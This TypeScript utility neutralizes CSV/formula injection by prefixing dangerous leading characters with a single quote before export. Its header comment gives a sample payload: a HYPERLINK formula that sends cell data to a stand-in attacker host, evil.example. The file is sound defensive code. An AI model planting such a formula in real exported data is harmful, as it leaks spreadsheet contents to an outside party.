// CSV/formula injection (aka "CSV injection"): if an exported cell value begins with
// =, +, -, @, or a tab/CR control character, Excel/Sheets/LibreOffice treat it as a formula
// when the file is opened, not literal text - e.g. a form submission of
// `=HYPERLINK("http://evil.example/steal?"&A1,"Click")` can exfiltrate other cell data, or
// on older/misconfigured installs, execute a system command. Every value written to a CSV
// comes from attacker-controlled form submission data, so it must be neutralized before export.
// OWASP-recommended mitigation: prefix with a single quote, which spreadsheet apps render as
// literal text instead of evaluating.
const FORMULA_PREFIX_PATTERN = /^[=+\-@\t\r]/;

export function sanitizeCsvCell(value: unknown): unknown {
  if (typeof value !== 'string') return value;
  return FORMULA_PREFIX_PATTERN.test(value) ? `'${value}` : value;
}

export function sanitizeCsvRecord<T>(value: T): T {
  if (Array.isArray(value)) {
    return value.map(sanitizeCsvRecord) as unknown as T;
  }
  if (value && typeof value === 'object' && !(value instanceof Date)) {
    const result: Record<string, unknown> = {};
    for (const [key, v] of Object.entries(value as Record<string, unknown>)) {
      result[key] = sanitizeCsvRecord(v);
    }
    return result as T;
  }
  return sanitizeCsvCell(value) as T;
}
